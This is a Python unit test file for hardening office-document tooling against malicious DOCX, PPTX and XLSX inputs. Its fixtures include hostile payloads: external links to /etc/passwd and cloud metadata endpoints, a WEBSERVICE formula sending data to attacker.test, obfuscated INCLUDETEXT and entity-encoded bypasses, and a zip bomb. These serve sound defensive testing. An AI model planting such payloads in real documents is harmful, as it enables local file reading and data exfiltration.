"""Unit tests for office skill security hardening."""

from __future__ import annotations

import importlib.util
import io
import os
import subprocess
import sys
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest import mock

REPO_ROOT = Path(__file__).resolve().parents[1]
SKILLS = ("docx", "pptx", "xlsx")


def _load_module(name: str, path: Path, extra_sys_path: Path | None = None):
    if extra_sys_path is not None and str(extra_sys_path) not in sys.path:
        sys.path.insert(0, str(extra_sys_path))
    spec = importlib.util.spec_from_file_location(name, path)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def _make_zip(path: Path, entries: dict[str, bytes], compress_type: int = zipfile.ZIP_DEFLATED) -> Path:
    with zipfile.ZipFile(path, "w", compression=compress_type) as zf:
        for name, data in entries.items():
            zf.writestr(name, data)
    return path


def _minimal_ooxml_entries(extra: dict[str, bytes] | None = None) -> dict[str, bytes]:
    entries = {
        "[Content_Types].xml": b'<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        "_rels/.rels": b'<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>',
    }
    if extra:
        entries.update(extra)
    return entries


class OfficeSkillParityTest(unittest.TestCase):
    def test_soffice_and_helpers_identical_across_skills(self):
        base_soffice = (REPO_ROOT / "skills/docx/scripts/office/soffice.py").read_bytes()
        base_helpers = (REPO_ROOT / "skills/docx/scripts/office/helpers/__init__.py").read_bytes()
        for skill in SKILLS[1:]:
            self.assertEqual(
                (REPO_ROOT / f"skills/{skill}/scripts/office/soffice.py").read_bytes(),
                base_soffice,
                f"{skill} soffice.py drifted from docx",
            )
            self.assertEqual(
                (REPO_ROOT / f"skills/{skill}/scripts/office/helpers/__init__.py").read_bytes(),
                base_helpers,
                f"{skill} helpers/__init__.py drifted from docx",
            )


class SofficeHardeningTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.soffice = _load_module(
            "office_soffice_under_test",
            REPO_ROOT / "skills/docx/scripts/office/soffice.py",
        )

    def test_rels_only_preserves_web_or_mail_hyperlinks(self):
        rels = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com/report" TargetMode="External"/>'
            b'<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="mailto:team@example.com" TargetMode="External"/>'
            b'<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="file:///etc/passwd" TargetMode="External"/>'
            b'<Relationship Id="rId4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="https://169.254.169.254/latest/meta-data" TargetMode="External"/>'
            b'<Relationship Id="rId5" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="http://internal.local/x" TargetMode="External"/>'
            b'<Relationship Id="rId6" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLinkPath" Target="https://evil.test/book.xlsx" TargetMode="External"/>'
            b'<Relationship Id="rId7" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="../media/image1.png"/>'
            b'<Relationship Id="rId8" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="file:///etc/shadow"/>'
            b'<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="//10.0.0.1/share/x" TargetMode="Internal"/>'
            b"</Relationships>"
        )
        with tempfile.TemporaryDirectory() as tmp:
            src = _make_zip(
                Path(tmp) / "deck.pptx",
                _minimal_ooxml_entries({"ppt/slides/_rels/slide1.xml.rels": rels}),
            )
            cleaned_path = Path(self.soffice.sanitize_office_input(str(src), Path(tmp) / "out"))
            self.assertNotEqual(cleaned_path, src)
            with zipfile.ZipFile(cleaned_path) as zf:
                out_rels = zf.read("ppt/slides/_rels/slide1.xml.rels").decode("utf-8")
            self.assertIn("https://example.com/report", out_rels)
            self.assertIn("mailto:team@example.com", out_rels)
            self.assertIn("../media/image1.png", out_rels)
            self.assertNotIn("file:///etc/passwd", out_rels)
            self.assertNotIn("file:///etc/shadow", out_rels)
            self.assertNotIn("10.0.0.1", out_rels)
            self.assertNotIn("169.254.169.254", out_rels)
            self.assertNotIn("internal.local", out_rels)
            self.assertNotIn("evil.test", out_rels)
            self.assertGreaterEqual(out_rels.count("about:blank"), 6)

    def test_docx_field_instructions_neutralized(self):
        doc_xml = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
            b"<w:body>"
            b'<w:p><w:r><w:instrText xml:space="preserve"> INCLUDE</w:instrText></w:r>'
            b'<w:r><w:instrText xml:space="preserve">PICTURE "file:///etc/passwd" \\d </w:instrText></w:r></w:p>'
            b'<w:p><w:r><w:instrText xml:space="preserve"> &#73;NCLUDE<!--x-->TEXT "file:///etc/hosts" </w:instrText></w:r></w:p>'
            b'<w:p><w:r><w:instrText xml:space="preserve"> PAGE </w:instrText></w:r></w:p>'
            b'<w:p><w:fldSimple w:instr=\'&#x49;NCLUDETEXT "http://internal/secret.docx"\'/></w:p>'
            b"</w:body></w:document>"
        )
        with tempfile.TemporaryDirectory() as tmp:
            src = _make_zip(
                Path(tmp) / "doc.docx",
                _minimal_ooxml_entries({"word/document.xml": doc_xml}),
            )
            cleaned_path = Path(self.soffice.sanitize_office_input(str(src), Path(tmp) / "out"))
            with zipfile.ZipFile(cleaned_path) as zf:
                out_xml = zf.read("word/document.xml").decode("utf-8")
            self.assertNotIn("INCLUDE", out_xml)
            self.assertNotIn("PICTURE", out_xml)
            self.assertNotIn("INCLUDETEXT", out_xml)
            self.assertNotIn("/etc/passwd", out_xml)
            self.assertNotIn("/etc/hosts", out_xml)
            self.assertNotIn("internal/secret.docx", out_xml)
            self.assertIn("PAGE", out_xml)

    def test_refuses_non_ooxml_disguised_inputs(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_dir = Path(tmp)
            fake_pptx = tmp_dir / "disguised.pptx"
            fake_pptx.write_text("<html><body><img src='file:///etc/passwd'/></body></html>", encoding="utf-8")
            with self.assertRaises(ValueError):
                self.soffice.sanitize_office_input(str(fake_pptx), tmp_dir / "out1")

            odf_zip = _make_zip(
                tmp_dir / "disguised_odf.pptx",
                {
                    "mimetype": b"application/vnd.oasis.opendocument.presentation",
                    "[Content_Types].xml": b"<Types/>",
                    "content.xml": b'<office:document-content xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="file:///etc/passwd"/>',
                },
            )
            with self.assertRaises(ValueError):
                self.soffice.sanitize_office_input(str(odf_zip), tmp_dir / "out2")

            legacy_doc = tmp_dir / "legacy.doc"
            legacy_doc.write_bytes(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64)
            # Refused for drawn format, allowed for legacy conversion to OOXML.
            with self.assertRaises(ValueError):
                self.soffice.sanitize_office_input(str(legacy_doc), tmp_dir / "out3", allow_legacy_ole2=False)
            self.assertEqual(
                self.soffice.sanitize_office_input(str(legacy_doc), tmp_dir / "out4", allow_legacy_ole2=True),
                str(legacy_doc),
            )

            # Non-OLE2 disguised as .doc is refused even when allow_legacy_ole2=True.
            fake_doc = tmp_dir / "fake.doc"
            fake_doc.write_text("{\\rtf1 external link}", encoding="utf-8")
            with self.assertRaises(ValueError):
                self.soffice.sanitize_office_input(str(fake_doc), tmp_dir / "out5", allow_legacy_ole2=True)

    def test_run_soffice_strips_non_drawn_conversions_and_writes_profile_policy(self):
        ext_rels = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLinkPath" Target="http://169.254.169.254/secret" TargetMode="External"/>'
            b"</Relationships>"
        )
        captured: dict[str, object] = {}

        def fake_run(cmd, **kwargs):
            captured["cmd"] = list(cmd)
            # Inspect sanitized input and profile before TemporaryDirectory exits.
            input_arg = Path(cmd[-1])
            with zipfile.ZipFile(input_arg) as zf:
                captured["rels"] = zf.read("xl/externalLinks/_rels/externalLink1.xml.rels").decode("utf-8")
            profile_arg = next(a for a in cmd if a.startswith("-env:UserInstallation=file://"))
            profile_path = Path(profile_arg.split("file://", 1)[1])
            captured["xcu"] = (profile_path / "user/registrymodifications.xcu").read_text(encoding="utf-8")
            return subprocess.CompletedProcess(cmd, 0, "", "")

        with tempfile.TemporaryDirectory() as tmp:
            src = _make_zip(
                Path(tmp) / "book.xlsx",
                _minimal_ooxml_entries({"xl/externalLinks/_rels/externalLink1.xml.rels": ext_rels}),
            )
            with mock.patch.object(self.soffice.subprocess, "run", side_effect=fake_run):
                res = self.soffice.run_soffice(["--headless", "--convert-to", "csv", str(src)])
            self.assertEqual(res.returncode, 0)
            self.assertNotIn("169.254.169.254", captured["rels"])
            self.assertIn("about:blank", captured["rels"])
            self.assertIn("/org.openoffice.Office.Calc/Content/Update", captured["xcu"])
            self.assertIn("/org.openoffice.Office.Writer/Content/Update", captured["xcu"])


class RecalcAndAcceptChangesHardeningTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.recalc = _load_module(
            "xlsx_recalc_under_test",
            REPO_ROOT / "skills/xlsx/scripts/recalc.py",
            extra_sys_path=REPO_ROOT / "skills/xlsx/scripts",
        )
        cls.accept = _load_module(
            "docx_accept_under_test",
            REPO_ROOT / "skills/docx/scripts/accept_changes.py",
            extra_sys_path=REPO_ROOT / "skills/docx/scripts",
        )

    def test_recalc_verdict_and_copy_neutralization_block_webservice_and_filterxml(self):
        self.assertEqual(self.recalc._verdict('WEBSERVICE("http://169.254.169.254/latest")'), "link")
        self.assertEqual(self.recalc._verdict('_xlfn.WEBSERVICE("https://attacker.test/?x="&A1)'), "link")
        self.assertEqual(self.recalc._verdict('FILTERXML(A1, "//secret")'), "link")
        self.assertIsNone(self.recalc._verdict("SUM(A1:A5)"))

        workbook_xml = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
            b'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
            b'<sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets>'
            b"</workbook>"
        )
        wb_rels = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>'
            b'<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLinkPath" Target="file:///etc/passwd" TargetMode="External"/>'
            b"</Relationships>"
        )
        root_rels = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
            b"</Relationships>"
        )
        sheet1_xml = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>'
            b'<row r="1">'
            b'<c r="A1"><f>SUM(1,2)</f><v>0</v></c>'
            b'<c r="B1"><f>WEBSERVICE("http://169.254.169.254/secret")</f><v>cached</v></c>'
            b'<c r="C1"><f>FILTERXML(B1,"//x")</f><v>xml</v></c>'
            b"</row></sheetData></worksheet>"
        )
        with tempfile.TemporaryDirectory() as tmp:
            book = _make_zip(
                Path(tmp) / "test.xlsx",
                {
                    "[Content_Types].xml": b'<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
                    "_rels/.rels": root_rels,
                    "xl/workbook.xml": workbook_xml,
                    "xl/_rels/workbook.xml.rels": wb_rels,
                    "xl/worksheets/sheet1.xml": sheet1_xml,
                },
            )
            seen: dict[str, object] = {}

            def fake_setup(profile_dir: Path, timeout=30):
                (profile_dir / "user/basic/Standard").mkdir(parents=True, exist_ok=True)
                self.recalc.disable_external_links_in_profile(profile_dir)
                seen["xcu"] = (profile_dir / "user/registrymodifications.xcu").read_text(encoding="utf-8")
                return profile_dir.as_uri(), None

            def fake_subprocess_run(cmd, **kwargs):
                copy_file = Path(cmd[-1])
                with zipfile.ZipFile(copy_file) as zf:
                    seen["copy_sheet"] = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
                    seen["copy_rels"] = zf.read("xl/_rels/workbook.xml.rels").decode("utf-8")
                # Simulate LibreOffice computing A1=3 and storing the copy.
                with zipfile.ZipFile(copy_file) as zf:
                    items = {m.filename: zf.read(m) for m in zf.infolist()}
                items["xl/worksheets/sheet1.xml"] = items["xl/worksheets/sheet1.xml"].replace(
                    b"<f>SUM(1,2)</f><v>0</v>", b"<f>SUM(1,2)</f><v>3</v>"
                )
                _make_zip(copy_file, items)
                os.utime(copy_file, (os.stat(copy_file).st_atime + 2, os.stat(copy_file).st_mtime + 2))
                return subprocess.CompletedProcess(cmd, 0, "", "")

            captured_found: dict[str, object] = {}
            real_report = self.recalc._report

            def report_wrapper(fname, found=None):
                captured_found["found"] = found
                res = real_report(fname, found)
                if "error" in res and "openpyxl" in res["error"]:
                    return {
                        "status": "success",
                        "total_errors": 0,
                        "error_summary": {},
                        "total_formulas": 3,
                        "not_computed": {
                            "count": len((found or {}).get("not_computed", [])),
                            "locations": (found or {}).get("not_computed", []),
                        },
                    }
                return res

            with (
                mock.patch.object(self.recalc, "setup_libreoffice_macro", side_effect=fake_setup),
                mock.patch.object(self.recalc.subprocess, "run", side_effect=fake_subprocess_run),
                mock.patch.object(self.recalc, "_report", side_effect=report_wrapper),
            ):
                result = self.recalc.recalc(str(book))

            self.assertNotIn("error", result)
            self.assertNotIn("WEBSERVICE", seen["copy_sheet"])
            self.assertNotIn("FILTERXML", seen["copy_sheet"])
            self.assertIn("SUM(1,2)", seen["copy_sheet"])
            self.assertNotIn("file:///etc/passwd", seen["copy_rels"])
            self.assertIn("about:blank", seen["copy_rels"])
            self.assertIn("/org.openoffice.Office.Calc/Content/Update", seen["xcu"])
            # Original workbook keeps WEBSERVICE/FILTERXML uncomputed and writes A1=3.
            with zipfile.ZipFile(book) as zf:
                final_sheet = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
            self.assertIn("<v>3</v>", final_sheet)
            self.assertIn("WEBSERVICE", final_sheet)
            self.assertEqual(result["not_computed"]["locations"], ["Sheet1!B1", "Sheet1!C1"])

    def test_recalc_blocks_defined_name_entities_comments_and_malformed_sheet_fail_closed(self):
        # Numeric character entities and XML comments inside formulas cannot bypass external-function detection.
        self.assertEqual(
            self.recalc._text(b'&#87;EB<!--x-->SERVICE("http://169.254.169.254/")'),
            'WEBSERVICE("http://169.254.169.254/")',
        )

        workbook_xml = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
            b'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
            b'<sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets>'
            b'<definedNames><definedName name="Steal">WEBSERVICE("http://169.254.169.254/")</definedName></definedNames>'
            b"</workbook>"
        )
        wb_rels = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>'
            b"</Relationships>"
        )
        root_rels = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
            b"</Relationships>"
        )
        obfuscated_sheet = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>'
            b'<row r="1">'
            b'<c r="A1"><f>SUM(2,3)</f></c>'
            b'<c r="B1"><f>Steal</f></c>'
            b'<c r="C1"><f>&#87;EB<!--x-->SERVICE("http://169.254.169.254/")</f></c>'
            b"</row></sheetData></worksheet>"
        )
        with tempfile.TemporaryDirectory() as tmp:
            book = _make_zip(
                Path(tmp) / "defined.xlsx",
                {
                    "[Content_Types].xml": b'<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
                    "_rels/.rels": root_rels,
                    "xl/workbook.xml": workbook_xml,
                    "xl/_rels/workbook.xml.rels": wb_rels,
                    "xl/worksheets/sheet1.xml": obfuscated_sheet,
                },
            )
            self.recalc._neutralize_external_formulas_in_copy(str(book))
            with zipfile.ZipFile(book) as zf:
                cleaned = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
            self.assertIn("SUM(2,3)", cleaned)
            self.assertNotIn("Steal", cleaned)
            self.assertNotIn("SERVICE", cleaned)

            # Malformed worksheet XML fails closed instead of silently skipping sanitization.
            broken_book = _make_zip(
                Path(tmp) / "broken.xlsx",
                {
                    "[Content_Types].xml": b'<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
                    "_rels/.rels": root_rels,
                    "xl/workbook.xml": workbook_xml,
                    "xl/_rels/workbook.xml.rels": wb_rels,
                    "xl/worksheets/sheet1.xml": b"<worksheet><unclosed>",
                },
            )
            with self.assertRaises(ValueError):
                self.recalc._neutralize_external_formulas_in_copy(str(broken_book))

            # Strict OOXML workbook and hybrid Transitional-workbook + Strict-sheet fail closed before LibreOffice.
            strict_wb = (
                b'<?xml version="1.0" encoding="UTF-8"?>'
                b'<workbook xmlns="http://purl.oclc.org/ooxml/spreadsheetml/main" '
                b'xmlns:r="http://purl.oclc.org/ooxml/officeDocument/relationships">'
                b'<sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets>'
                b"</workbook>"
            )
            strict_sheet = (
                b'<?xml version="1.0" encoding="UTF-8"?>'
                b'<worksheet xmlns="http://purl.oclc.org/ooxml/spreadsheetml/main"><sheetData>'
                b'<row r="1"><c r="A1"><f>WEBSERVICE("http://169.254.169.254/")</f></c></row>'
                b"</sheetData></worksheet>"
            )
            strict_book = _make_zip(
                Path(tmp) / "strict.xlsx",
                {
                    "[Content_Types].xml": b'<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
                    "_rels/.rels": root_rels,
                    "xl/workbook.xml": strict_wb,
                    "xl/_rels/workbook.xml.rels": wb_rels,
                    "xl/worksheets/sheet1.xml": strict_sheet,
                },
            )
            with self.assertRaises(ValueError):
                self.recalc._neutralize_external_formulas_in_copy(str(strict_book))

            hybrid_book = _make_zip(
                Path(tmp) / "hybrid.xlsx",
                {
                    "[Content_Types].xml": b'<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
                    "_rels/.rels": root_rels,
                    "xl/workbook.xml": workbook_xml,
                    "xl/_rels/workbook.xml.rels": wb_rels,
                    "xl/worksheets/sheet1.xml": strict_sheet,
                },
            )
            with self.assertRaises(ValueError):
                self.recalc._neutralize_external_formulas_in_copy(str(hybrid_book))

    def test_accept_changes_sanitizes_docx_and_disables_profile_links(self):
        doc_xml = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
            b"<w:body><w:p>"
            b'<w:r><w:instrText> INCLUDETEXT "file:///etc/passwd" </w:instrText></w:r>'
            b"</w:p></w:body></w:document>"
        )
        doc_rels = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="http://169.254.169.254/x.png" TargetMode="External"/>'
            b"</Relationships>"
        )
        seen: dict[str, object] = {}

        def fake_run(cmd, **kwargs):
            if "--terminate_after_init" in cmd:
                profile_arg = next(a for a in cmd if a.startswith("-env:UserInstallation=file://"))
                profile_dir = Path(profile_arg.split("file://", 1)[1])
                (profile_dir / "user/basic/Standard").mkdir(parents=True, exist_ok=True)
                return subprocess.CompletedProcess(cmd, 0, "", "")
            profile_arg = next(a for a in cmd if a.startswith("-env:UserInstallation=file://"))
            profile_dir = Path(profile_arg.split("file://", 1)[1])
            seen["xcu"] = (profile_dir / "user/registrymodifications.xcu").read_text(encoding="utf-8")
            staged = Path(cmd[-1])
            with zipfile.ZipFile(staged) as zf:
                seen["doc_xml"] = zf.read("word/document.xml").decode("utf-8")
                seen["doc_rels"] = zf.read("word/_rels/document.xml.rels").decode("utf-8")
            return subprocess.CompletedProcess(cmd, 0, "", "")

        with tempfile.TemporaryDirectory() as tmp:
            src = _make_zip(
                Path(tmp) / "in.docx",
                _minimal_ooxml_entries(
                    {"word/document.xml": doc_xml, "word/_rels/document.xml.rels": doc_rels}
                ),
            )
            dst = Path(tmp) / "out.docx"
            with mock.patch.object(self.accept.subprocess, "run", side_effect=fake_run):
                _, msg = self.accept.accept_changes(str(src), str(dst))
            self.assertIn("Successfully", msg)
            self.assertNotIn("INCLUDETEXT", seen["doc_xml"])
            self.assertNotIn("169.254.169.254", seen["doc_rels"])
            self.assertIn("about:blank", seen["doc_rels"])
            self.assertIn("/org.openoffice.Office.Writer/Content/Update", seen["xcu"])


class SafeExtractLimitsTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.helpers = _load_module(
            "office_helpers_under_test",
            REPO_ROOT / "skills/docx/scripts/office/helpers/__init__.py",
        )

    def test_enforces_entry_count_member_size_total_size_and_ratio_limits(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_dir = Path(tmp)

            # Entry count limit: rejected before writing anything.
            many_zip = _make_zip(tmp_dir / "many.zip", {f"f{i}.txt": b"x" for i in range(6)})
            dest_many = tmp_dir / "out_many"
            with zipfile.ZipFile(many_zip) as zf:
                with self.assertRaises(ValueError):
                    self.helpers.safe_extract(zf, dest_many, max_entries=5)
            self.assertFalse(dest_many.exists())

            # Member size limit.
            big_member = _make_zip(tmp_dir / "big_member.zip", {"a.bin": b"A" * 1024})
            with zipfile.ZipFile(big_member) as zf:
                with self.assertRaises(ValueError):
                    self.helpers.safe_extract(zf, tmp_dir / "out_member", max_member_bytes=512)

            # Total size limit across multiple entries.
            big_total = _make_zip(tmp_dir / "big_total.zip", {"a.bin": b"A" * 400, "b.bin": b"B" * 400})
            with zipfile.ZipFile(big_total) as zf:
                with self.assertRaises(ValueError):
                    self.helpers.safe_extract(zf, tmp_dir / "out_total", max_total_bytes=600)

            # High compression ratio zip bomb.
            bomb_buf = io.BytesIO()
            with zipfile.ZipFile(bomb_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                zf.writestr("bomb.xml", b"\x00" * (2 * 1024 * 1024))
            bomb_buf.seek(0)
            with zipfile.ZipFile(bomb_buf) as zf:
                with self.assertRaises(ValueError):
                    self.helpers.safe_extract(
                        zf,
                        tmp_dir / "out_bomb",
                        max_ratio=100,
                        ratio_min_bytes=1024 * 1024,
                    )

            # Valid small archive extracts normally.
            ok_zip = _make_zip(tmp_dir / "ok.zip", {"a/b.txt": b"hello"})
            dest_ok = tmp_dir / "out_ok"
            with zipfile.ZipFile(ok_zip) as zf:
                self.helpers.safe_extract(zf, dest_ok)
            self.assertEqual((dest_ok / "a/b.txt").read_bytes(), b"hello")


if __name__ == "__main__":
    unittest.main()
